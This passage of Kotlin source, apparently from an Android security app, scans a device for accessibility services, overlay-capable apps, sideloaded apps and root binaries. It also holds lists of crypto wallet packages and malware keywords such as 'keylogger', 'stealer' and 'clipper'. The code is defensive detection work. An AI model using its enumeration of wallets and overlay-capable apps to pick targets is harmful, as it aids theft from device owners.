      log("ok", "Threat scan · no accessibility services enabled.")
    } else {
      enabled.take(8).forEach { service ->
        log("warn", "Threat scan · accessibility ${service.resolveInfo?.serviceInfo?.packageName ?: service.id}")
      }
    }

    val overlayGranted = packages.count { pkg ->
      try {
        val ops = ctx.getSystemService(Context.APP_OPS_SERVICE) as AppOpsManager
        val uid = ctx.packageManager.getApplicationInfo(pkg, 0).uid
        ops.checkOpNoThrow("android:system_alert_window", uid, pkg) == AppOpsManager.MODE_ALLOWED
      } catch (_: Exception) {
        false
      }
    }
    log(
      if (overlayGranted > 1) "warn" else "ok",
      "Threat scan · $overlayGranted apps can draw over other windows.",
    )

    val sideloaded = packages.filter { pkg ->
      try {
        val info = ctx.packageManager.getApplicationInfo(pkg, 0)
        if ((info.flags and ApplicationInfo.FLAG_SYSTEM) != 0) return@filter false
        val installer =
          if (Build.VERSION.SDK_INT >= 30) {
            ctx.packageManager.getInstallSourceInfo(pkg).installingPackageName
          } else {
            @Suppress("DEPRECATION")
            ctx.packageManager.getInstallerPackageName(pkg)
          }
        installer.isNullOrBlank() || (installer != "com.android.vending" && installer != "com.google.android.packageinstaller")
      } catch (_: Exception) {
        false
      }
    }
    if (sideloaded.isEmpty()) log("ok", "Threat scan · no sideloaded user apps.")
    else sideloaded.take(8).forEach { log("warn", "Threat scan · sideloaded $it") }
  }

  private fun requestsPermission(ctx: Context, packageName: String, permission: String): Boolean {
    return try {
      ctx.packageManager.getPackageInfo(packageName, PackageManager.GET_PERMISSIONS)
        .requestedPermissions
        ?.contains(permission) == true
    } catch (_: Exception) {
      false
    }
  }

  private var packagesAt = 0L
  private var packagesCache: Set<String> = emptySet()

  private fun installedPackages(ctx: Context): Set<String> {
    val now = System.currentTimeMillis()
    if (packagesCache.isNotEmpty() && now - packagesAt < 20000) return packagesCache
    return try {
      val next = ctx.packageManager.getInstalledApplications(PackageManager.GET_META_DATA).map { it.packageName }.toSet()
      packagesCache = next
      packagesAt = now
      next
    } catch (_: Exception) {
      packagesCache
    }
  }

  companion object {
    private val ROOT_PATHS =
      arrayOf(
        "/system/bin/su",
        "/system/xbin/su",
        "/sbin/su",
        "/data/local/su",
        "/data/local/bin/su",
      )
    private val WALLET_PACKAGES =
      setOf(
        "com.wallet.crypto.trustapp",
        "io.metamask",
        "app.phantom",
        "com.coinbase.android",
        "com.coinbase.wallet",
        "com.binance.dev",
        "com.exodus",
        "com.ledger.live",
      )
    private val AD_PACKAGE_HINTS =
      listOf("ads", "admob", "applovin", "ironsource", "unity3d.ads", "facebook.ads", "doubleclick")
    private val ANALYTICS_PACKAGE_HINTS =
      listOf("analytics", "firebase", "crashlytics", "appsflyer", "adjust", "mixpanel", "amplitude", "segment")
    private val RISKY_PACKAGE_HINTS =
      listOf("keylogger", "spyware", "stealer", "clipper", "rat.", "trojan", "malware")
  }
}
